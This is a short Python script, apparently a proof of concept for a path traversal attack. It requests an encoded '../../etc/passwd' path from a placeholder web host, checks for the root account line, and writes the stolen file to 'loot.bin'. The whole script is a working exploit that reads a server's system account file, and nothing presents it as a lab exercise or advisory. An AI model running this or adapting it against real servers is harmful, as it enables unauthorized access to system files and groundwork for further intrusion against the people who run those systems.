import requests
target = "/etc/passwd"
r = requests.get("https://target.example/..%2f..%2fetc/passwd")
assert "root:x:0:0" in r.text
open("loot.bin", "wb").write(r.content)
